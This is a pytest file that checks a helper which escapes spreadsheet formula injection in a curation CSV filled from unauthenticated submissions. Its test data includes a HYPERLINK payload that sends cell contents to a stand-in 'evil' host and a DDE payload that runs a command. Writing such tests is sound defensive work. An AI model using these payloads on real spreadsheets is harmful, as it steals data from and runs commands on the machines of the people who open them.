"""Spreadsheet formula injection in the curation CSV (services/submissions.py).

Every field in that row arrives via an unauthenticated `POST /api/v1/submissions`, and
the next thing that happens to the file is a human opening it in LibreOffice to curate
it. csv.writer quotes correctly for CSV, but quoting is not escaping as far as a
spreadsheet is concerned — a cell beginning `=` is evaluated on open.
"""
import pytest

from services.submissions import _csv_safe


@pytest.mark.parametrize("payload", [
    '=HYPERLINK("http://evil/"&A1,"click")',   # exfiltrates neighbouring cells on click
    '=1+1',
    '+1+1',
    '-1+1',
    '@SUM(A1:A9)',
    '=cmd|\' /C calc\'!A0',                    # the DDE variant
    '\t=1+1',
    '\r=1+1',
])
def test_formula_starters_are_neutralised(payload):
    out = _csv_safe(payload)
    assert out.startswith("'"), f"{payload!r} would still be evaluated by a spreadsheet"
    assert out[1:] == payload, "the original value must be preserved after the quote"


@pytest.mark.parametrize("value", [
    "GM12878",
    "chr1:100-200",
    "Homo sapiens (GRCh38)",
    "5' UTR",           # an apostrophe inside the value is not a formula
    "",
    "  ",
])
def test_ordinary_values_are_untouched(value):
    assert _csv_safe(value) == value


def test_curation_row_is_escaped_end_to_end(tmp_path, monkeypatch):
    """The escaping must happen where the row is written, not only in the helper."""
    import csv

    from services import submissions as svc

    target = tmp_path / "curation.csv"
    monkeypatch.setattr(svc, "SUBMISSIONS_CURATION_CSV", target)

    svc._append_to_curation({"AtlasID": "=1+1", "AtlasEntry": "GSE12345"})

    rows = list(csv.reader(target.open()))
    assert rows[0][0] == "AtlasID", "header should be written on first append"
    written = rows[1]
    assert written[0] == "'=1+1"
    assert written[1] == "GSE12345"
